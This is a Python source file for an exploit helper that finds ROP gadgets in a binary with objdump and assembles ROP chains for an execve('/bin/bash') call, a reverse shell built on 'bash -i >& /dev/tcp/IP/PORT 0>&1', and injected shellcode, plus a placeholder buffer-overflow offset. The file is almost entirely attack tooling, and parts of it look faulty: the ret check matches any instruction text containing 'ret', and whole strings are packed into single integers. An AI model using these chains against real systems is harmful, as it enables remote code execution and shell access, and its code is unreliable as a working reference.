import subprocess
import re
from typing import List, Dict, Optional

class RopGadgetFinder:
    def __init__(self, binary_path: str):
        self.binary_path = binary_path
        self.gadgets: List[Dict[str, str]] = []

    def find_gadgets(self, max_depth: int = 6) -> List[Dict[str, str]]:
        """
        Disassembles the binary and looks for ROP gadgets:
        a 'ret' instruction (or ret opcode) plus up to max_depth preceding instructions.
        Returns a list of gadgets, each including the 'address', the 'gadget' string, and 'depth'.
        """
        try:
            result = subprocess.run(
                ["objdump", "-d", self.binary_path],
                capture_output=True,
                text=True
            )
            if result.stderr:
                print(f"[ERROR] objdump failed: {result.stderr}")
                return []

            lines = result.stdout.splitlines()
            addr_re = re.compile(r"^\s*([0-9a-fA-F]+):\s+((?:[0-9a-fA-F]{2}\s+)+)\s+(.+)$")

            parsed_instructions = []
            for line in lines:
                match = addr_re.match(line)
                if match:
                    addr_str, bytes_hex, instr = match.groups()
                    parsed_instructions.append((addr_str, bytes_hex.strip(), instr.strip()))

            gadgets = []
            def is_ret(addr_str, bytes_hex, instr):
                lower_instr = instr.lower()
                if "ret" in lower_instr:
                    return True
                byte_list = bytes_hex.lower().split()
                if not byte_list:
                    return False
                first_byte = byte_list[0]
                if first_byte in ("c3", "cb", "c2", "ca"):
                    return True
                return False

            for i, (addr_str, bytes_hex, instr) in enumerate(parsed_instructions):
                if is_ret(addr_str, bytes_hex, instr):
                    start_idx = max(0, i - max_depth)
                    snippet = []
                    for j in range(start_idx, i):
                        p_addr, p_bytes, p_instr = parsed_instructions[j]
                        snippet.append(f"{p_addr}: {p_instr}")
                    snippet.append(f"{addr_str}: {instr}")
                    gadgets.append({
                        "address": addr_str,
                        "gadget": " ; ".join(snippet),
                        "depth": len(snippet) - 1
                    })

            gadgets.sort(key=lambda g: int(g["address"], 16))
            self.gadgets = gadgets
            return gadgets

        except Exception as e:
            print(f"[ERROR] Failed to find gadgets: {e}")
            return []

    def filter_gadgets(self, patterns: List[str] = None) -> List[Dict[str, str]]:
        if not patterns:
            return self.gadgets
        filtered = []
        for g in self.gadgets:
            gadget_lower = g["gadget"].lower()
            for p in patterns:
                parts = p.lower().split()
                if all(part in gadget_lower for part in parts):
                    filtered.append(g)
                    break
        print(f"[DEBUG] Filtered {len(filtered)} gadgets with patterns {patterns}")
        return filtered

    def analyze_gadgets(self) -> Dict[str, Optional[Dict[str, str]]]:
        """Analyze available gadgets for ROP chain building."""
        useful = {
            "pop_rdi": next((g for g in self.gadgets if "pop %rdi" in g["gadget"]), None),
            "pop_rsi": next((g for g in self.gadgets if "pop %rsi" in g["gadget"]), None),
            "pop_rdx": next((g for g in self.gadgets if "pop %rdx" in g["gadget"]), None),
            "pop_rax": next((g for g in self.gadgets if "pop %rax" in g["gadget"]), None),
            "pop_rbx": next((g for g in self.gadgets if "pop %rbx" in g["gadget"]), None),
            "mov_rdi": next((g for g in self.gadgets if "mov" in g["gadget"] and "%rdi" in g["gadget"] and "ret" in g["gadget"]), None),
            "mov_mem": next((g for g in self.gadgets if "mov" in g["gadget"] and "(" in g["gadget"] and "ret" in g["gadget"]), None),
            "xor_rdi": next((g for g in self.gadgets if "xor %edi, %edi" in g["gadget"]), None),
            "xor_rsi": next((g for g in self.gadgets if "xor %esi, %esi" in g["gadget"]), None),
            "xor_rdx": next((g for g in self.gadgets if "xor %edx, %edx" in g["gadget"]), None),
            "syscall": next((g for g in self.gadgets if "syscall" in g["gadget"]), None),
            "ret": next((g for g in self.gadgets if g["gadget"].strip().endswith("ret")), None)
        }
        print("[DEBUG] Analyzed gadgets:", {k: v["address"] if v else None for k, v in useful.items()})
        return useful

    def build_chains(self, bss_addr: int, ip: str = "127.0.0.1", port: int = 4444, shellcode: bytes = None) -> Dict[str, List[Dict[str, int]]]:
        """Build three ROP chains based on available gadgets."""
        gadgets = self.analyze_gadgets()
        chains = {"execve_bash": [], "reverse_shell": [], "shellcode": []}

        # Helper to add gadgets to chain
        def add_gadget(chain, gadget, value=None):
            if gadget:
                chain.append({"addr": int(gadget["address"], 16), "value": value})
            else:
                chain.append({"addr": None, "value": value})

        def str_to_int(s: str) -> int:
            return int.from_bytes(s.encode() + b"\0", "little")

        # Chain 1: execve("/bin/bash", NULL, NULL)
        bin_bash = str_to_int("/bin/bash")
        if gadgets["pop_rdi"]:
            add_gadget(chains["execve_bash"], gadgets["pop_rdi"], bss_addr)
        elif gadgets["xor_rdi"]:
            add_gadget(chains["execve_bash"], gadgets["xor_rdi"])  # rdi = 0, needs adjustment
        if gadgets["pop_rbx"]:
            add_gadget(chains["execve_bash"], gadgets["pop_rbx"], bin_bash)
        if gadgets["mov_mem"]:
            add_gadget(chains["execve_bash"], gadgets["mov_mem"])  # mov %rbx, [bss_addr]
        if gadgets["pop_rsi"]:
            add_gadget(chains["execve_bash"], gadgets["pop_rsi"], 0)
        elif gadgets["xor_rsi"]:
            add_gadget(chains["execve_bash"], gadgets["xor_rsi"])
        if gadgets["pop_rdx"]:
            add_gadget(chains["execve_bash"], gadgets["pop_rdx"], 0)
        elif gadgets["xor_rdx"]:
            add_gadget(chains["execve_bash"], gadgets["xor_rdx"])
        if gadgets["pop_rax"]:
            add_gadget(chains["execve_bash"], gadgets["pop_rax"], 59)
        if gadgets["syscall"]:
            add_gadget(chains["execve_bash"], gadgets["syscall"])

        # Chain 2: Reverse shell (bash -i >& /dev/tcp/IP/PORT 0>&1)
        rev_str = f"bash -i >& /dev/tcp/{ip}/{port} 0>&1"
        rev_int = str_to_int(rev_str)
        rev_len = len(rev_str) + 1
        if gadgets["pop_rdi"]:
            add_gadget(chains["reverse_shell"], gadgets["pop_rdi"], bss_addr)
        if gadgets["pop_rbx"]:
            add_gadget(chains["reverse_shell"], gadgets["pop_rbx"], rev_int)
        if gadgets["mov_mem"]:
            add_gadget(chains["reverse_shell"], gadgets["mov_mem"])
            for i in range(8, rev_len, 8):
                chunk = rev_str[i-8:i] if i <= len(rev_str) else rev_str[i-8:]
                add_gadget(chains["reverse_shell"], gadgets["pop_rdi"], bss_addr + i)
                add_gadget(chains["reverse_shell"], gadgets["pop_rbx"], str_to_int(chunk))
                add_gadget(chains["reverse_shell"], gadgets["mov_mem"])
        if gadgets["pop_rsi"]:
            add_gadget(chains["reverse_shell"], gadgets["pop_rsi"], 0)
        elif gadgets["xor_rsi"]:
            add_gadget(chains["reverse_shell"], gadgets["xor_rsi"])
        if gadgets["pop_rdx"]:
            add_gadget(chains["reverse_shell"], gadgets["pop_rdx"], 0)
        elif gadgets["xor_rdx"]:
            add_gadget(chains["reverse_shell"], gadgets["xor_rdx"])
        if gadgets["pop_rax"]:
            add_gadget(chains["reverse_shell"], gadgets["pop_rax"], 59)
        if gadgets["syscall"]:
            add_gadget(chains["reverse_shell"], gadgets["syscall"])

        # Chain 3: Execute shellcode
        if shellcode:
            shell_len = len(shellcode)
            if gadgets["pop_rdi"]:
                add_gadget(chains["shellcode"], gadgets["pop_rdi"], bss_addr)
            if gadgets["pop_rbx"]:
                add_gadget(chains["shellcode"], gadgets["pop_rbx"], int.from_bytes(shellcode[:8], "little"))
            if gadgets["mov_mem"]:
                add_gadget(chains["shellcode"], gadgets["mov_mem"])
                for i in range(8, shell_len, 8):
                    chunk = shellcode[i-8:i] if i <= shell_len else shellcode[i-8:]
                    add_gadget(chains["shellcode"], gadgets["pop_rdi"], bss_addr + i)
                    add_gadget(chains["shellcode"], gadgets["pop_rbx"], int.from_bytes(chunk, "little"))
                    add_gadget(chains["shellcode"], gadgets["mov_mem"])
            if gadgets["ret"]:
                add_gadget(chains["shellcode"], gadgets["ret"], bss_addr)  # Jump to shellcode

        return chains

    def calculate_offset(self, addr: int, vuln_type: str, func: str = None) -> Optional[int]:
        """Estimate offset to overwrite return address for a vulnerability."""
        if vuln_type != "buffer_overflow":
            print("[DEBUG] Only buffer_overflow supported for now")
            return None
        
        # Placeholder: Fixed offset (e.g., 40 bytes for char buf[32] + rbp + ret)
        default_offset = 40
        print(f"[DEBUG] Calculating offset for {hex(addr)} in {func or 'unknown'} - using default {default_offset}")
        return default_offset

    def export_chain(self, chain: List[Dict[str, int]], filename: str):
        """Export a single chain to a file."""
        with open(filename, "w") as f:
            for step in chain:
                addr = f"0x{step['addr']:x}" if step["addr"] else "N/A"
                val = f"0x{step['value']:x}" if step["value"] is not None else "N/A"
                f.write(f"{addr}: {val}\n")
        print(f"[green]Exported chain to {filename}[/green]")   
